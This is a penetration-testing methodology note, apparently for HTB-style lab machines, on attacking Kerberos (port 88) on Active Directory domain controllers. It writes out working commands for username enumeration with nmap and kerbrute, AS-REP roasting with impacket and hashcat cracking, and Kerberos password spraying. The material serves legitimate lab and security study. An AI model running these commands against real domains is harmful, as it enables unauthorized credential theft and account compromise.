---
tags: [service, ad]
---
# 88 - Kerberos

> The authentication protocol of Active Directory. Its mere presence tells you **this is a Domain Controller** —
> and it hands you user enumeration and crackable hashes before you have a single credential.
> Related: [[Service Enumeration Methodology]] · [[AD MOC]] · [[Kerberos Attacks]] · [[389 - LDAP]] · [[135-139-445 - SMB]]

## What it is
Kerberos is the ticket-based auth system that AD runs on. **Port 88 open ≈ you are looking at a Domain
Controller.** The moment you see it, pivot your whole mindset to AD: there's an LDAP directory (389), SMB
(445), and DNS (53) on the same host, and the goal is a domain credential → Domain Admin.

The full attack theory (AS-REP roasting, Kerberoasting, delegation, golden/silver tickets) lives in
[[Kerberos Attacks]]. This note is the **enumeration entry point** — what you do at the port before you have creds.

## First moves — confirm the DC and grab the domain
```bash
nmap -p88 -sV $IP                         # names the realm/domain in the service output
sudo nmap -p88 --script krb5-enum-users --script-args krb5-enum-users.realm='CORP.HTB' $IP
```
Get the domain/hostname early (from Kerberos, SMB `smb-os-discovery`, or the LDAP base DN) and add it to hosts —
many AD tools need the FQDN, not the IP:
```bash
echo "$IP  dc.corp.htb corp.htb dc" | sudo tee -a /etc/hosts
```

## Username enumeration (no creds needed)
Kerberos leaks whether a username exists: the DC replies differently for valid vs invalid principals
(pre-auth required vs `PRINCIPAL UNKNOWN`). **kerbrute** is the tool:
```bash
kerbrute userenum -d corp.htb --dc $IP /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
```
A validated user list is the seed for everything else → [[Password Attacks MOC]].

## AS-REP Roasting (still no creds — cheapest possible AD win)
Any account with **pre-authentication disabled** will hand you an AS-REP encrypted with its password hash,
crackable offline. With the user list from above:
```bash
impacket-GetNPUsers corp.htb/ -no-pass -usersfile users.txt -dc-ip $IP -format hashcat -outputfile asrep.txt
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
```
Full detail (and Kerberoasting, which needs one cred) → [[Kerberos Attacks]] · [[Hash Cracking]].

## Password spraying via Kerberos
kerbrute sprays against 88 quickly and quietly (no SMB lockout noise). **Read the lockout policy first**
(`rpcclient` `getdompwinfo` / `nxc smb --pass-pol`) so you don't lock the domain:
```bash
kerbrute passwordspray -d corp.htb --dc $IP users.txt 'Winter2024!'
```
→ [[135-139-445 - SMB]] · [[Online Brute Force]]

## Pitfalls  #rabbit-hole
- **Clock skew** — Kerberos fails with `KRB_AP_ERR_SKEW` if your clock differs from the DC by >5 minutes.
  Sync before any Kerberos action: `sudo ntpdate <dc>` or `sudo rdate -n <dc>`.
- Using the IP instead of the FQDN — most Kerberos tooling needs `corp.htb`/`dc.corp.htb` resolvable. Fix
  `/etc/hosts` first.
- Seeing 88 and still treating the box like a standalone host — 88 means **domain**; go straight to [[AD MOC]].
- kerbrute needs the correct realm/domain casing; get it from the DC, don't guess.
